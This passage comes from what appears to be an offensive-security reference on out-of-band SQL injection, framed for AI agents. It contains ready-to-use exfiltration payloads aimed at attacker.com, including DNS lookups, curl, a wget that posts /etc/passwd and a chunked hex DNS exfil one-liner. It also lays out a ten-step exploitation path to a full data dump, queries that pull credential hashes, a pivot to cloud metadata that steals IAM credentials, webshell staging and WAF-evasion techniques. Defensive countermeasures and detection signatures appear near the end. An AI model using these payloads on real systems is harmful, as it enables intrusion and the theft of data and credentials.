**P-WAF-14**: PostgreSQL -- dollar-quoted strings
```sql
COPY (SELECT $$$$) TO PROGRAM $$nslookup data.attacker.com$$
```
DB: PostgreSQL | Bypass: Dollar quoting avoids single-quote detection

**P-WAF-15**: PostgreSQL -- CHR() concatenation
```sql
COPY (SELECT '') TO PROGRAM CHR(110)||CHR(115)||CHR(108)||CHR(111)||CHR(111)||CHR(107)||CHR(117)||CHR(112)
```
DB: PostgreSQL | Bypass: Character code construction hides keywords

### OS Command OOB Payloads (10)

**P-OS-01**: Windows -- nslookup DNS exfil
```
nslookup DATA.attacker.com
```
Platform: Windows | Protocol: DNS | Use: Via xp_cmdshell or COPY TO PROGRAM

**P-OS-02**: Windows -- certutil HTTP exfil
```
certutil -urlcache -split -f http://DATA.attacker.com/file c:\windows\temp\x
```
Platform: Windows | Protocol: HTTP+DNS | Use: Signed Microsoft binary, proxy-aware

**P-OS-03**: Windows -- PowerShell DNS resolve
```
powershell Resolve-DnsName DATA.attacker.com
```
Platform: Windows | Protocol: DNS | Use: PowerShell-based DNS resolution

**P-OS-04**: Windows -- PowerShell HTTP exfil
```
powershell -c "IWR http://attacker.com/?d=DATA"
```
Platform: Windows | Protocol: HTTP | Use: Full HTTP client

**P-OS-05**: Linux -- nslookup DNS exfil
```
nslookup DATA.attacker.com
```
Platform: Linux | Protocol: DNS | Use: Via COPY TO PROGRAM

**P-OS-06**: Linux -- dig DNS exfil
```
dig DATA.attacker.com
```
Platform: Linux | Protocol: DNS | Use: More reliable than nslookup on some distros

**P-OS-07**: Linux -- host command DNS exfil
```
host DATA.attacker.com
```
Platform: Linux | Protocol: DNS | Use: Lightweight DNS lookup

**P-OS-08**: Linux -- curl HTTP exfil
```
curl http://attacker.com/?d=DATA
```
Platform: Linux | Protocol: HTTP | Use: Full HTTP client

**P-OS-09**: Linux -- wget POST file exfil
```
wget --post-file /etc/passwd http://attacker.com/exfil
```
Platform: Linux | Protocol: HTTP | Use: Bulk file exfiltration

**P-OS-10**: Windows -- chunked hex DNS exfil (large data)
```cmd
cmd /v /c "ipconfig > output && certutil -encodehex -f output output.hex 4 && powershell $text=Get-Content output.hex;$subdomain=$text.replace(' ','');$j=11111;foreach($i in $subdomain){$final=$j.tostring()+'.'+$i+'.file.attacker.com';$j+=1;nslookup $final}"
```
Platform: Windows | Protocol: DNS | Use: Multi-line output via sequenced hex DNS queries

---

## Exploitation (10 Steps: OOB Confirmation to Full Data Dump)

### Step 1: Identify Injection Point
Find a parameter, cookie, or header that is interpolated into a SQL query. Confirm injection exists via standard techniques (error, boolean, syntax break).

### Step 2: Determine Database Type
Fingerprint the backend: `@@version` (MSSQL), `banner FROM v$version` (Oracle), `version()` (MySQL/PG). Use error message syntax or conditional timing if blind.

### Step 3: Set Up OOB Listener
Launch Burp Collaborator or interactsh. Record the unique callback domain.

### Step 4: Confirm OOB Connectivity
Inject the minimum viable OOB payload for the identified database (see Detection and Validation section). Verify DNS/HTTP interaction arrives at the listener.

### Step 5: Enumerate Databases
Extract database names via OOB subdomain encoding. MSSQL: `master..sysdatabases`. Oracle: `all_users` or `v$database`. PostgreSQL: `pg_database`.

### Step 6: Enumerate Tables
Extract table names for the target database. Iterate with OFFSET or ROWNUM to cycle through tables one per DNS query.

### Step 7: Enumerate Columns
Extract column names for high-value tables (users, credentials, sessions, payments).

### Step 8: Extract Sensitive Data
Extract passwords, tokens, PII from identified columns. Use hex encoding and chunking for large values.

### Step 9: Escalate Access (Stager)
If the data volume justifies it, pivot to the Stager technique: enable xp_cmdshell, write a webshell, or create a database user for direct connection.

### Step 10: Document Evidence
Record every OOB interaction with timestamps, DNS query logs, HTTP request logs, and the SQL payloads that triggered them. Screenshots of Collaborator/interactsh output. This is the evidence that proves exploitation.

---

## Post-Exploitation

### OOB to RCE Per Database

| Database | OOB to RCE Path | Privilege Required |
|----------|----------------|-------------------|
| MSSQL | xp_cmdshell -> arbitrary OS commands | sysadmin |
| MSSQL | OLE Automation -> download+execute stager | sysadmin+OLE |
| MSSQL | CLR Assembly -> custom .NET code in SQL | sysadmin |
| Oracle | UTL_HTTP -> download webshell + DBMS_SCHEDULER execute | DBA |
| Oracle | Java stored procedure -> Runtime.exec() | CREATE JAVA PRIVS |
| PostgreSQL | COPY TO PROGRAM -> arbitrary OS commands | Superuser |
| PostgreSQL | system() C UDF -> arbitrary OS commands | Superuser+CREATE |
| DuckDB | read_csv_auto/httpfs -> file read + HTTP exfil | Query execution |

### Credential Extraction

Once OOB connectivity is confirmed, extract authentication material:

```sql
-- MSSQL: SQL login hashes
SELECT name, password_hash FROM sys.sql_logins

-- MSSQL: Windows service account
SELECT service_account FROM sys.dm_server_services

-- Oracle: DBA password hashes
SELECT username, password FROM dba_users

-- PostgreSQL: MD5 password hashes
SELECT usename, passwd FROM pg_shadow
```

### Cloud Pivot

If the database runs on a cloud instance with an attached IAM role:

1. Use OOB (UTL_HTTP, COPY TO PROGRAM+curl, DuckDB read_csv_auto) to reach `http://169.254.169.254/latest/meta-data/iam/security-credentials/`
2. Extract temporary AWS credentials (AccessKeyId, SecretAccessKey, SessionToken)
3. Use credentials to access AWS services: S3 buckets, Lambda functions, Secrets Manager, DynamoDB
4. Potentially escalate to full AWS account compromise

---

## Detection Evasion

### Fallback Chains Per Database

When the primary OOB function is blocked, systematically try alternatives:

```
MSSQL:  xp_dirtree -> xp_fileexist -> xp_subdirs -> fn_xe_file_target_read_file
        -> OPENROWSET -> OLE Automation -> CLR Assembly -> Linked Server DNS
        -> WebDAV UNC (HTTP instead of SMB)

Oracle: UTL_HTTP -> UTL_INADDR -> DBMS_LDAP.INIT -> HTTPURITYPE
        -> XMLType XXE -> DBMS_XMLGEN -> UTL_TCP -> UTL_SMTP

MySQL:  LOAD_FILE -> INTO OUTFILE UNC -> LOAD DATA INFILE -> UDF custom library

PgSQL:  COPY TO PROGRAM -> dblink_connect -> CREATE EXTENSION dblink
        -> lo_export UNC (Windows) -> system() C UDF
```

### 15 Firewall/WAF Bypass Techniques

| # | Technique | Database | Description |
|---|-----------|----------|-------------|
| 1 | Alternative UNC function | MSSQL | xp_fileexist/xp_subdirs when xp_dirtree blocked |
| 2 | OPENROWSET outbound TCP | MSSQL | TCP connection instead of SMB, different signature |
| 3 | CLR Assembly | MSSQL | Custom .NET code, no keyword match possible |
| 4 | Linked Server DNS | MSSQL | sp_addlinkedserver forces hostname DNS resolution |
| 5 | WebDAV UNC (port 80) | MSSQL | UNC over HTTP instead of SMB, bypasses port 445 blocks |
| 6 | UTL_INADDR DNS-only | Oracle | When UTL_HTTP revoked, DNS still works |
| 7 | DBMS_LDAP.INIT | Oracle | Rarely restricted, forces DNS lookup via LDAP init |
| 8 | HTTPURITYPE | Oracle | Separate grant from UTL_HTTP, different code path |
| 9 | XMLType XXE | Oracle | XML parser bypasses network ACLs on unpatched |
| 10 | EXECUTE IMMEDIATE | Oracle | Dynamic PL/SQL hides function names from WAF |
| 11 | String concatenation | Cross-DB | `'mas'+'ter..xp_'+'dir'+'tree'` breaks keyword matching |
| 12 | Hex/Unicode encoding | MSSQL | `EXEC(0x7870...)` -- WAF sees hex, not function name |
| 13 | Comment injection | Cross-DB | `xp_dir/**/tree` or `UTL_HT/**/P` splits keywords |
| 14 | Case randomization | Cross-DB | `xP_DiRtReE` -- WAFs with exact-match miss these |
| 15 | Dollar-quoted strings | PostgreSQL | `$$nslookup data.attacker.com$$` avoids quote detection |

---

## Variations and Edge Cases

### Windows-Only Techniques (UNC Path Dependency)

UNC paths (`\\hostname\share`) are a Windows-specific mechanism. They trigger SMB connections that include DNS resolution. Functions that accept file paths (xp_dirtree, LOAD_FILE, lo_export, ATTACH DATABASE) only trigger OOB callbacks when the underlying OS resolves UNC paths.

**Impact**: MySQL on Linux has effectively zero OOB capability. PostgreSQL on Linux uses COPY TO PROGRAM (OS commands) instead of UNC paths. MSSQL on Linux (since 2017) cannot use UNC-based OOB functions -- xp_cmdshell with nslookup/curl is required instead.

### Oracle ACL Restrictions and Bypasses

Since Oracle 12c, network utility packages (UTL_HTTP, UTL_INADDR, UTL_TCP, UTL_SMTP) require explicit network ACL grants. Without them, calls raise `ORA-24247` (network access denied by access control list).

**Bypass order**:
1. DBMS_LDAP.INIT -- often granted to PUBLIC, not covered by same ACL
2. XMLType XXE -- uses XML parser, separate code path from network ACLs (unpatched only)
3. SYS.DBMS_LDAP.INIT -- SYS schema variant may have different grants
4. DBMS_XMLGEN -- XML generation with embedded external entities

### MySQL Linux Limitation

PentestMonkey explicitly notes DNS exfiltration from MySQL on Linux is "Impossible?" via standard SQL functions. The only path: deploy a UDF (User Defined Function) compiled as a shared library (`.so`) that implements network operations. This requires write access to `@@plugin_dir` and the CREATE FUNCTION privilege -- both significant barriers.

### PostgreSQL Superuser Requirement

COPY TO PROGRAM requires superuser. Starting with PostgreSQL 11, the `pg_execute_server_program` role can also execute it. However, most PostgreSQL deployments do not grant this role to application-level users. If superuser is not available, the only OOB path is dblink (requires extension installation + DBA privileges).

### SQLite -- Effectively No OOB

SQLite runs in-process with no server daemon and no built-in networking. The only OOB paths are:
- `ATTACH DATABASE '//attacker.com/z' AS z` -- Windows only, UNC path
- `load_extension('\\attacker.com\share\evil.dll')` -- Windows only, disabled by default

For practical purposes, SQLite has no OOB capability.

### DuckDB Embedded OOB (Novel)

DuckDB's in-process architecture means OOB happens through legitimate features (HTTP fetch, S3 access) rather than utility functions. No special privileges needed -- if the application allows SQL expressions to reach DuckDB, full OOB capability is available. See the dedicated DuckDB subsection under Level 4 Techniques.

### Asynchronous OOB (Fire-and-Forget)

Some applications execute SQL asynchronously -- the query is submitted to a queue and processed after the HTTP response is sent. Boolean blind and time-based blind both fail because there is no response timing to measure. OOB is the only technique that works because the outbound callback is independent of the web response lifecycle.

### DNS over HTTPS (DoH) Exfiltration

If the database host uses DNS over HTTPS resolvers (Cloudflare 1.1.1.1, Google 8.8.8.8 via DoH), traditional DNS monitoring at the network perimeter will not see the exfiltration queries -- they are encrypted inside HTTPS. This makes OOB exfiltration even harder to detect but does not change the attacker's methodology.

---

## Modern Stack Specifics

### DuckDB in Analytics Pipelines

> **See also:** The dedicated DuckDB subsection under Level 4 Techniques provides comprehensive coverage of the embedded OLAP OOB paradigm, including CVE-2024-9264 complete analysis, DuckDB security controls and their gaps, function surface reference, modern data stack attack surface analysis, and the "invisible database problem."

DuckDB is increasingly embedded in data engineering tools. In every case, it runs in-process with the host application's permissions, cloud credentials, and file system access. The injection patterns vary by tool:

- **dbt (data build tool)**: Jinja2-to-SQL compilation. Supply chain attack via malicious dbt package overriding adapter macros executes with DuckDB's full capabilities including `read_csv_auto()`, httpfs, and S3 credential access
- **Jupyter Notebooks**: `duckdb.sql()` or JupySQL `%%sql` magic. Runs as kernel user -- often a service account with IAM roles for data lake access
- **BI Tools (Metabase, Superset, Redash)**: Custom SQL queries in dashboards. DuckDB engine has no sandboxing beyond what the BI tool provides
- **Apache Airflow / Dagster / Prefect**: DuckDB operators in DAGs. Untrusted DAG parameters (API triggers, webhooks) enable OOB from the orchestrator's execution environment
- **Evidence.dev**: SQL-based reporting with DuckDB as default data source. SQL in Markdown files
- **Streamlit / Gradio**: Data apps with user-provided filter values interpolated into `duckdb.sql()` calls
- **MotherDuck**: Hybrid execution -- local queries retain full local permissions, cloud queries are sandboxed
- **DuckDB-WASM (Browser)**: Browser sandbox **neutralizes all OOB vectors** -- no filesystem, CORS restrictions on HTTP, no shell execution

The common pattern: DuckDB runs in-process, inheriting the host application's network access, file system permissions, and cloud credentials. There is no database-level firewall to configure. The defense pattern from Grafana's CVE-2024-9264 patch applies: use a sandboxed SQL engine with a function allowlist, or set `enable_external_access=false` and `lock_configuration=true` before any user-influenced SQL executes.

### Cloud-Native Databases (OOB Limitations)

| Cloud Service | OOB Status | Notes |
|--------------|------------|-------|
| AWS RDS (MSSQL) | Limited | xp_cmdshell disabled, no sysadmin, but xp_dirtree may work |
| AWS RDS (PostgreSQL) | Blocked | COPY TO PROGRAM disabled, no superuser |
| AWS RDS (Oracle) | Restricted | Network ACLs managed by AWS, limited UTL_HTTP access |
| AWS Aurora | Restricted | Lambda integration may provide alternative OOB path |
| Azure SQL | Limited | Similar to RDS -- most OOB functions disabled |
| GCP Cloud SQL | Restricted | Managed environment limits OOB functions |
| Supabase (PostgreSQL) | Blocked | COPY TO PROGRAM disabled, but dblink may be available |

**Key insight**: Managed cloud databases disable the most dangerous OOB functions (xp_cmdshell, COPY TO PROGRAM) but may leave lower-privilege UNC-path functions (xp_dirtree, xp_fileexist) accessible.

### Serverless Functions as OOB Targets

Lambda/Cloud Functions that execute SQL (via connection pooling to RDS) may produce OOB callbacks that originate from the Lambda execution environment's NAT gateway IP -- not the database server IP. This complicates detection correlation but does not prevent exfiltration.

### Container Network Policies

Kubernetes NetworkPolicy and Docker network isolation can block OOB by restricting egress from database containers. However:
- DNS (port 53) is usually allowed for service discovery
- CoreDNS/kube-dns proxying makes DNS exfiltration queries look like legitimate cluster DNS traffic
- Without explicit egress deny rules, all outbound traffic is permitted by default

---

## Real-World Examples

### Enterprise CVEs (10)

#### CVE-2023-48788 -- Fortinet FortiClientEMS (CVSS 9.8)
Unauthenticated SQLi in DAS component against MSSQL backend. Exploitation uses stacked queries to re-enable xp_cmdshell (`sp_configure`) and execute arbitrary commands. Webhook.site used as OOB callback for target validation. CISA KEV listed. Active exploitation confirmed by Kaspersky (October 2024). Horizon3.ai published complete PoC chain.

#### CVE-2024-43468 -- Microsoft SCCM (CVSS 9.8)
> **Cross-reference**: Also documented on [01-Classic-In-Band.md](01-Classic-In-Band.md) as a classic stacked-query SQLi. OOB relevance documented here as primary.

Unauthenticated SQLi in MP_Location service. Queries execute as the SCCM machine account with sysadmin role on MSSQL. All OOB techniques (xp_dirtree DNS, xp_cmdshell, OLE Automation) directly applicable with maximum privilege. Synacktiv PoC released November 2024. CISA KEV added February 2026.

#### CVE-2024-8924 -- ServiceNow (CVSS 8.7)
> **Cross-reference**: Also documented on [04-Boolean-Based-Blind.md](04-Boolean-Based-Blind.md) as a boolean-based blind SQLi. OOB relevance documented here for DNS exfiltration path.

Unauthenticated blind SQLi in core Now Platform. Boolean-based and time-based confirmed. OOB/DNS exfiltration is the optimal exploitation path for data extraction at scale from this blind vector.

#### CVE-2024-6670 -- Progress WhatsUp Gold (CVSS 9.8)
Pre-auth SQLi in `HasErrors` method enables admin password change. MSSQL backend with xp_dirtree/xp_cmdshell OOB chains directly applicable. Active RCE attacks since August 2024 (Trend Micro). CISA KEV listed. Metasploit module published.

#### CVE-2023-34362 -- MOVEit Transfer (CVSS 9.8)
> **Cross-reference**: Also documented on [01-Classic-In-Band.md](01-Classic-In-Band.md) as the largest SQLi breach in history and on [04-Boolean-Based-Blind.md](04-Boolean-Based-Blind.md) with context note. OOB exfiltration channel analysis is primary here.

SQLi in `/human.aspx` against MSSQL backend. Cl0p ransomware group deployed LEMURLOOT webshell as persistent OOB exfiltration channel. 3,000+ US entities, 8,000+ organizations globally, ~94 million individuals. The defining SQLi-to-OOB breach chain of the decade.

#### CVE-2024-42327 -- Zabbix Server (CVSS 9.9)
SQLi in `CUser.get` API function (`addRelatedObjects`). Exploitable by any user with API access (default User role). Supports MySQL, PostgreSQL, and Oracle backends. Oracle deployments enable UTL_HTTP/UTL_INADDR OOB. PostgreSQL deployments enable COPY TO with DNS exfiltration.

#### CVE-2021-27101 -- Accellion FTA (CVSS 9.8)
SQLi via crafted Host header. FIN11/Cl0p deployed DEWMODE webshell as persistent OOB channel. ~100 organizations attacked, ~25 significant data theft (Shell, Kroger, Morgan Stanley, Qualys, Singtel, Reserve Bank of New Zealand).

#### CVE-2024-9264 -- Grafana DuckDB (CVSS 9.9/8.8)
SQL expression injection via DuckDB CLI in Grafana 11.x. Viewer-level access (lowest auth). Requires DuckDB binary on server. DuckDB httpfs enables HTTP OOB exfiltration, `read_blob`/`read_text` enable arbitrary file read, `getenv` extracts environment variables, `shellfs` community extension enables RCE. Grafana removed the entire feature in the patch and replaced it with a sandboxed SQL engine with function allowlist. Affected: 11.0.0-11.0.5, 11.1.0-11.1.6, 11.2.0-11.2.1. See dedicated DuckDB subsection under Level 4 Techniques for complete analysis.

#### CVE-2024-36412 -- SuiteCRM (CVSS 10.0)
Perfect CVSS score. Unauthenticated SQLi in `responseEntryPoint` via `event` parameter. CRM databases contain high-value PII. OOB techniques enable stealthy extraction of customer records without application-layer logging.

#### CVE-2024-21080 -- Oracle E-Business Suite (CVSS 6.5)
SQLi in REST Services component. Oracle-native target -- UTL_HTTP, UTL_INADDR, DBMS_LDAP, and HTTPURITYPE OOB techniques directly applicable. EBS contains financial, HR, and supply chain data.

### Technical Writeups (6)

| Source | Title | Key Technique |
|--------|-------|--------------|
| Horizon3.ai | CVE-2023-48788 FortiClientEMS Deep Dive | MSSQL xp_cmdshell re-enablement, webhook.site OOB callback |
| NetSPI | Second-Order SQLi with Stored Procedures and DNS-Based Egress | xp_dirtree DNS exfiltration in real pentest engagement |
| Ryan Wendel | DNS Exfiltration through Blind SQLi in MSSQL via Burp Collaborator | Hex-encoded DNS subdomains with ordering prefixes |
| Tarlogic | Red Team Tales 0x01: From MSSQL SQLi to RCE | xp_cmdshell to certutil HTTP exfiltration (signed binary, proxy-aware) |
| PentestBlog | Data Exfiltration with DNS in SQLi Attacks | All-DBMS DNS exfiltration comparison, 30x speed vs. time-based |
| Lee Chun How | Out-of-Band SQL Injection (InfoSec Write-ups) | Burp Collaborator as universal OOB listener for bug bounty |

### Conference Talks (3)

| Talk | Presenter | Conference | Contribution |
|------|-----------|-----------|-------------|
| OAST: Out-of-Band Application Security Testing | PortSwigger Research | PortSwigger Blog | Coined OAST term; Collaborator democratized OOB testing; zero false positives methodology |
| DNS Exfiltration and Out-of-Band Attacks | Nitesh Shilpkar (PwC Singapore) | DeepSec 2018 | DNS protocol abuse, xp_dirtree/UTL_HTTP practical examples, detection guidance |
| Cracking the Lens | James Kettle (PortSwigger) | Black Hat USA 2017 | OOB callbacks for invisible infrastructure; Collaborator Everywhere extension |

### Academic Research (2)

| Paper | Author | Contribution |
|-------|--------|-------------|
| Data Retrieval over DNS in SQL Injection Attacks (arXiv 1303.3047) | Miroslav Stampar (sqlmap author) | Foundational paper; implemented sqlmap `--dns-domain`; performance benchmarks |
| DNS Exfiltration Detection in the Presence of Adversarial Attacks (IJIS 2023) | Various | Detection evasion arms race; slow exfiltration patterns; legitimate-looking domain generation |

---

## Skill Progression Path

| Level | Skill | Milestone |
|-------|-------|-----------|
| **0 -- Foundations** | Understand DNS as a data channel, OOB concept | Can explain how a DNS query carries data |
| **1 -- First Callback** | Basic xp_dirtree/UTL_INADDR DNS test | Trigger a DNS callback in a lab environment |
| **2 -- Data Extraction** | SUBSTRING chunking, hex encoding | Extract a password via DNS subdomains |
| **3 -- Multi-DB** | Oracle XXE, MSSQL OLE, PostgreSQL COPY | Exploit OOB across 3+ database engines |
| **4 -- Stager** | Deploy persistent exfil channel via OOB bootstrap | Use OOB to stage a webshell or enable xp_cmdshell |
| **5 -- Evasion** | WAF bypass chains, encoding, alternative functions | Extract data when primary OOB functions are blocked |
| **6 -- Cloud/Modern** | DuckDB httpfs, cloud metadata SSRF, OAST methodology | Exploit OOB in modern analytics stacks and cloud environments |
| **7 -- Custom Tooling** | Build DNS/HTTP listeners, automate exfil reassembly | Write Python listener that decodes chunked hex DNS exfil |
| **8 -- APT-Level** | Cl0p playbook analysis, async OOB, persistent channels | Understand and replicate enterprise-scale OOB breach patterns |

---

## Defensive Countermeasures

### Network-Level Defenses

| Control | Effectiveness | Notes |
|---------|--------------|-------|
| **Egress filtering on DB servers** | HIGH | Block all outbound DNS/HTTP/SMB from database hosts. Route DNS through internal-only resolvers. |
| **DNS monitoring** | HIGH | Alert on DNS queries from database server IPs to novel/external domains. Database servers should rarely be DNS-active. |
| **Network segmentation** | HIGH | Isolate database servers in a dedicated VLAN with no direct internet access. |
| **Block SMB outbound (port 445)** | MEDIUM | Prevents UNC-based exfiltration but not DNS or HTTP OOB. |
| **DNS sinkhole for anomalous queries** | MEDIUM | Detect unusual subdomain lengths (>20 chars), hex patterns, high entropy labels. |

### Database-Level Defenses

| Control | Database | Notes |
|---------|----------|-------|
| Disable xp_cmdshell | MSSQL | `sp_configure 'xp_cmdshell', 0; RECONFIGURE;` |
| Disable OLE Automation | MSSQL | `sp_configure 'Ole Automation Procedures', 0;` |
| Disable Ad Hoc Distributed Queries | MSSQL | Blocks OPENROWSET |
| Revoke EXECUTE on xp_dirtree from PUBLIC | MSSQL | `REVOKE EXECUTE ON xp_dirtree TO PUBLIC` |
| Restrict network ACLs | Oracle | Only grant UTL_HTTP/UTL_INADDR to accounts that need it |
| Revoke EXECUTE on DBMS_LDAP from PUBLIC | Oracle | Often overlooked grant |
| Disable COPY TO PROGRAM | PostgreSQL | Do not grant superuser to application accounts |
| Disable load_extension | SQLite | Default behavior -- do not enable |
| Disable httpfs extension | DuckDB | Do not install/load in production |

### Application-Level Defenses

- **Parameterized queries** -- the only complete defense against SQL injection of any type
- **Principle of least privilege** -- database connections should use accounts with minimal permissions (no sysadmin, no FILE privilege, no superuser)
- **WAF rules for OOB signatures** -- detect xp_dirtree, UTL_HTTP, DBMS_LDAP, LOAD_FILE, COPY TO PROGRAM, XMLType+DOCTYPE patterns in input
- **Audit logging on OOB functions** -- monitor database audit logs for calls to known OOB-capable functions

### OOB-Specific Detection Signatures

Monitor for these patterns in database audit logs, network traffic, and WAF logs:

**SQL-level signatures**:
- `xp_dirtree`, `xp_fileexist`, `xp_subdirs`, `xp_cmdshell` in any query
- `UTL_HTTP`, `UTL_INADDR`, `DBMS_LDAP`, `HTTPURITYPE`, `UTL_TCP`, `UTL_SMTP`
- `EXTRACTVALUE`, `xmltype`, `DOCTYPE`, `ENTITY`, `SYSTEM`
- `LOAD_FILE`, `INTO OUTFILE`, `INTO DUMPFILE`, `LOAD DATA INFILE`
- `COPY TO PROGRAM`, `dblink`, `dblink_connect`
- UNC path patterns: `\\` followed by a domain name

**DNS-level signatures**:
- DNS queries from database server IPs to unknown external domains
- Subdomain labels with unusual length (>20 chars) containing hex or base64 patterns
- Burst DNS queries to novel domains (high query rate from non-DNS-active hosts)
- DNS queries containing database artifact patterns (version strings, hash-like values)

**Network-level signatures**:
- Outbound HTTP from database server IPs to unknown external hosts
- SMB (TCP 445) connections from database servers to external IPs
- LDAP (TCP 389) connections from database servers to unknown hosts
- Known OOB interaction domains: `*.burpcollaborator.net`, `*.oast.pro`, `*.oast.fun`, `*.interact.sh`

---

## References

### Primary Sources
- PortSwigger -- Blind SQL Injection: https://portswigger.net/web-security/sql-injection/blind
- PortSwigger -- SQL Injection Cheat Sheet: https://portswigger.net/web-security/sql-injection/cheat-sheet
- PortSwigger Research -- OAST: https://portswigger.net/blog/oast-out-of-band-application-security-testing
- OWASP WSTG 4.7.5 -- Testing for SQL Injection: https://owasp.org/www-project-web-security-testing-guide/stable/4-Web_Application_Security_Testing/07-Input_Validation_Testing/05-Testing_for_SQL_Injection

### Standards
- CWE-89 -- Improper Neutralization of Special Elements in SQL Command: https://cwe.mitre.org/data/definitions/89.html
- CAPEC-7 -- Blind SQL Injection: https://capec.mitre.org/data/definitions/7.html

### Labs
- PortSwigger Lab -- OOB Interaction: https://portswigger.net/web-security/sql-injection/blind/lab-out-of-band-interaction
- PortSwigger Lab -- OOB Data Exfiltration: https://portswigger.net/web-security/sql-injection/blind/lab-out-of-band-data-exfiltration

### CVEs
- CVE-2023-48788 (FortiClientEMS): https://nvd.nist.gov/vuln/detail/CVE-2023-48788
- CVE-2024-43468 (Microsoft SCCM): https://nvd.nist.gov/vuln/detail/CVE-2024-43468
- CVE-2024-8924 (ServiceNow): https://nvd.nist.gov/vuln/detail/CVE-2024-8924
- CVE-2024-6670 (WhatsUp Gold): https://nvd.nist.gov/vuln/detail/CVE-2024-6670
- CVE-2023-34362 (MOVEit Transfer): https://nvd.nist.gov/vuln/detail/CVE-2023-34362
- CVE-2024-42327 (Zabbix): https://nvd.nist.gov/vuln/detail/CVE-2024-42327
- CVE-2021-27101 (Accellion FTA): https://nvd.nist.gov/vuln/detail/CVE-2021-27101
- CVE-2024-9264 (Grafana DuckDB): https://nvd.nist.gov/vuln/detail/CVE-2024-9264
- CVE-2024-36412 (SuiteCRM): https://nvd.nist.gov/vuln/detail/CVE-2024-36412
- CVE-2024-21080 (Oracle EBS): https://nvd.nist.gov/vuln/detail/CVE-2024-21080

### Writeups
- Horizon3.ai -- CVE-2023-48788 Deep Dive: https://horizon3.ai/attack-research/attack-blogs/cve-2023-48788-fortinet-forticlientems-sql-injection-deep-dive/
- NetSPI -- Second-Order SQLi DNS Egress: https://www.netspi.com/blog/technical-blog/web-application-pentesting/second-order-sql-injection-with-stored-procedures-dns-based-egress/
- Ryan Wendel -- DNS Exfiltration via Blind SQLi: https://www.ryanwendel.com/2020/02/20/dns-exfiltration-thru-blind-sql-injection-in-a-mssql-environment/
- Tarlogic -- Red Team Tales: https://www.tarlogic.com/blog/red-team-tales-0x01/
- PentestBlog -- DNS Exfiltration in SQLi: https://pentest.blog/data-ex-filtration-with-dns-in-sqli-attacks/

### Academic Papers
- Stampar, M. -- Data Retrieval over DNS in SQL Injection Attacks: https://arxiv.org/abs/1303.3047
- DNS Exfiltration Detection (IJIS 2023): https://link.springer.com/article/10.1007/s10207-023-00723-w
- Real-Time DNS Exfiltration Detection via ML (Electronics 2023): https://www.mdpi.com/2079-9292/12/6/1467

### Tools
- sqlmap: https://sqlmap.org
- interactsh: https://github.com/projectdiscovery/interactsh
- ODAT: https://github.com/quentinhardy/odat
- Collabfiltrator: https://github.com/0xC01DF00D/Collabfiltrator
- PowerUpSQL: https://github.com/NetSPI/PowerUpSQL

### Breach Reports
- CISA Advisory AA23-158A (MOVEit): https://www.cisa.gov/news-events/cybersecurity-advisories/aa23-158a
- CISA Advisory AA21-055A (Accellion FTA): https://www.cisa.gov/news-events/cybersecurity-advisories/aa21-055a

### Payload Repositories
- PayloadsAllTheThings -- MSSQL: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/SQL%20Injection/MSSQL%20Injection.md
- PayloadsAllTheThings -- Oracle: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/SQL%20Injection/OracleSQL%20Injection.md
- PayloadsAllTheThings -- PostgreSQL: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/SQL%20Injection/PostgreSQL%20Injection.md
- NetSPI -- SQL Server UNC Path Injection Cheat Sheet: https://github.com/NetSPI/PowerUpSQL/wiki/SQL-Server---UNC-Path-Injection-Cheat-Sheet

---

## AI Agent Metadata

```json
{
  "id": "WEB-CAT01-SQLi-OutOfBand",
  "title": "Out-of-Band (OOB) SQL Injection",
  "category": "CAT-01-Injection-Attacks",
  "subcategory": "SQL Injection",
  "variant": "Out-of-Band",
  "severity": "CRITICAL",
  "cvss_base": 9.8,
  "cwe": ["CWE-89"],
  "capec": ["CAPEC-7"],
  "owasp": "A05:2025",
  "mitre_attack": ["T1190", "T1059", "T1505.003", "T1552.001", "T1005", "T1048.003", "T1048.001", "T1041", "T1071.004"],
  "affected_databases": ["MSSQL", "Oracle", "PostgreSQL", "MySQL", "DuckDB", "SQLite"],
  "oob_functions": {
    "mssql": ["xp_dirtree", "xp_fileexist", "xp_subdirs", "xp_cmdshell", "fn_xe_file_target_read_file", "fn_get_audit_file", "fn_trace_gettable", "OPENROWSET", "sp_OACreate", "CLR Assembly", "sp_add_jobstep"],
    "oracle": ["XMLType XXE", "UTL_INADDR", "UTL_HTTP", "HTTPURITYPE", "DBMS_LDAP.INIT", "UTL_TCP", "UTL_SMTP", "DBMS_CLOUD", "DBMS_XMLGEN"],
    "postgresql": ["COPY TO PROGRAM", "dblink_connect", "lo_export", "system() UDF"],
    "mysql": ["LOAD_FILE (UNC)", "INTO OUTFILE (UNC)", "UDF sys_exec"],
    "duckdb": ["read_csv_auto (HTTP)", "read_text", "read_blob", "read_json_auto (HTTP)", "httpfs extension", "COPY TO (S3)", "read_parquet (S3)", "ATTACH (HTTPS/S3)", "getenv (CLI)", "http_request ext (HTTP POST)", "shellfs ext (RCE)"]
  },
  "exfiltration_protocols": ["DNS", "HTTP", "HTTPS", "SMB", "LDAP", "SMTP", "TCP", "S3"],
  "tools": ["Burp Collaborator", "interactsh", "sqlmap", "ODAT", "Collabfiltrator", "PowerUpSQL", "Responder"],
  "cves_documented": [
    "CVE-2023-48788",
    "CVE-2024-43468",
    "CVE-2024-8924",
    "CVE-2024-6670",
    "CVE-2023-34362",
    "CVE-2024-42327",
    "CVE-2021-27101",
    "CVE-2024-9264",
    "CVE-2024-36412",
    "CVE-2024-21080"
  ],
  "cross_referenced_cves": {
    "CVE-2024-43468": "01-Classic-In-Band.md",
    "CVE-2024-8924": "04-Boolean-Based-Blind.md",
    "CVE-2023-34362": "01-Classic-In-Band.md, 04-Boolean-Based-Blind.md"
  },
  "payload_count": 115,
  "waf_bypass_techniques": 15,
  "key_research": [
    "PortSwigger -- OAST methodology (zero false positive OOB detection)",
    "Stampar 2012 -- DNS data retrieval (sqlmap --dns-domain foundation)",
    "Horizon3.ai -- CVE-2023-48788 xp_cmdshell re-enablement chain",
    "CVE-2024-9264 -- DuckDB embedded OLAP OOB (novel vector)"
  ],
  "unique_coverage": [
    "DuckDB embedded OLAP OOB paradigm shift (CVE-2024-9264) -- architectural analysis, security controls gaps, modern data stack attack surface",
    "DuckDB community extension OOB (http_request POST exfil, shellfs RCE)",
    "Stager technique (4-phase OOB bootstrap methodology)",
    "Cl0p breach playbook analysis (MOVEit + Accellion)",
    "Per-DB fallback chains for WAF evasion",
    "Custom DNS/HTTP listener code (Python)",
